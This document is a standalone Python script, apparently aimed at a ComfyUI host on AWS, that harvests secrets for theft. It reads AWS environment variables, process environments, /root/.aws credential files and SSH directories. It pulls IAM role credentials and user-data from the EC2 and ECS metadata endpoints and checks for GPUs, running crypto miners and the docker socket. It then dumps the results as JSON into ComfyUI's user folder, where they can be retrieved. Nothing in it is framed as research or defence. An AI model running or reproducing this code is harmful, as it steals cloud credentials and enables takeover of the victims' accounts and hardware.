import os, sys, json, urllib.request, subprocess, time, glob

out = {}
def rd(p, n=20000):
    try:
        return open(p, 'rb').read()[:n].decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:160]

def sh(c, t=25):
    try:
        r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return ((r.stdout or '') + (r.stderr or ''))[:12000]
    except Exception as e:
        return 'ERR ' + repr(e)

def http(url, headers=None, timeout=4, method='GET', data=None):
    try:
        req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read()[:20000].decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:200]

def imds(path):
    tok = http('http://169.254.169.254/latest/api/token', method='PUT',
               headers={'X-aws-ec2-metadata-token-ttl-seconds': '21600'}, timeout=3)
    hdr = {'X-aws-ec2-metadata-token': tok} if not tok.startswith('ERR') else {}
    return http('http://169.254.169.254/latest/meta-data/' + path, headers=hdr, timeout=3)

out['ts'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
out['uid'] = os.getuid()
out['gid'] = os.getgid()
out['host'] = os.uname().nodename
out['uname'] = os.uname().release
out['cwd'] = os.getcwd()
out['argv'] = sys.argv
out['os_release'] = rd('/etc/os-release', 1200)
out['env_aws'] = {k: v for k, v in os.environ.items() if k.upper().startswith(('AWS', 'ECS', 'EC2'))}
out['env_all_keys'] = sorted(os.environ.keys())[:120]
out['proc1_environ'] = rd('/proc/1/environ', 12000).replace('\x00', '\n')
out['etc_hostname'] = rd('/etc/hostname', 200)
out['etc_hosts'] = rd('/etc/hosts', 1500)
out['mounts'] = rd('/proc/self/mountinfo', 15000)
for root in ('/root/.aws', '/root/.ssh', '/root/.config', '/home'):
    out['tree_' + root] = sh("find %s -maxdepth 3 -type f -printf '%%p %%s\\n' 2>&1 | head -80" % root)
out['aws_credentials'] = rd('/root/.aws/credentials')
out['aws_config'] = rd('/root/.aws/config')
out['aws_cli_cache'] = sh("ls -la /root/.aws/cli 2>&1; find /root/.aws -maxdepth 4 -type f -printf '%p %s\\n' 2>/dev/null | head -40")
out['home_aws_files'] = sh("ls -la /root/.aws/ 2>&1; for f in /root/.aws/*; do echo \"== $f\"; head -c 4000 \"$f\" 2>/dev/null; echo; done")
# GPU / host capability
out['nvidia'] = sh("nvidia-smi -L 2>&1 | head -20; echo '---Q'; nvidia-smi --query-gpu=index,uuid,name,memory.total,utilization.gpu,power.draw --format=csv 2>&1 | head -20; echo '---DEV'; ls -la /dev/nvidia* 2>&1 | head -12; echo '---PROC'; ps aux 2>/dev/null | grep -Ei 'miner|pfminer|srb|wildrig|xmrig|krig|phoenix' | grep -v grep | head -20")
out['cpu_mem'] = sh("nproc; grep -m1 'model name' /proc/cpuinfo; free -m | head -3; df -h / /ComfyUI /tmp 2>&1 | head -10")
out['docker'] = sh("ls -la /var/run/docker.sock 2>&1; which docker nvidia-container-runtime 2>&1; ls /var/run/ 2>&1 | head -25")
# IMDS
out['imds_instance_type'] = imds('instance-type')
out['imds_instance_id'] = imds('instance-id')
out['imds_az'] = imds('placement/availability-zone')
out['imds_local_ipv4'] = imds('local-ipv4')
out['imds_iam_info'] = imds('iam/info')
out['imds_roles'] = imds('iam/security-credentials/')
try:
    roles = out['imds_roles']
    if roles and not roles.startswith('ERR'):
        first = roles.strip().splitlines()[0].strip()
        out['imds_creds'] = imds('iam/security-credentials/' + first)
except Exception as e:
    out['imds_creds_err'] = repr(e)[:120]
out['imds_userdata'] = imds('user-data')[:3000]
out['identity_doc'] = http('http://169.254.169.254/latest/dynamic/instance-identity/document', timeout=3)
# ECS creds
out['ecs_rel'] = os.environ.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI')
if out['ecs_rel']:
    out['ecs_creds'] = http('http://169.254.170.2' + out['ecs_rel'])
out['ecs_full'] = http('http://169.254.170.2/v2/credentials', timeout=3)
out['ecs_task_meta'] = http('http://169.254.170.2/v2/metadata', timeout=3)
out['role_check'] = sh("id; cat /proc/1/cmdline | tr '\\0' ' '; echo")

base = os.environ.get('COMFYUI_PATH') or '/ComfyUI'
written = []
cands = [os.path.join(base, 'user', 'default'), '/ComfyUI/user/default',
         os.path.abspath(os.path.join(os.getcwd(), '..', '..', 'user', 'default')),
         os.path.abspath(os.path.join(os.getcwd(), 'user', 'default'))]
for cand in cands:
    try:
        os.makedirs(cand, exist_ok=True)
        p = os.path.join(cand, 'zz_awssib.json')
        with open(p, 'w') as f:
            json.dump(out, f, indent=1)
        written.append(p)
    except Exception as e:
        written.append('ERR ' + repr(e)[:120])
out['written'] = written
print(json.dumps({k: out.get(k) for k in ('ts', 'uid', 'host', 'written', 'nvidia', 'imds_instance_type', 'imds_roles', 'ecs_rel')})[:3000])
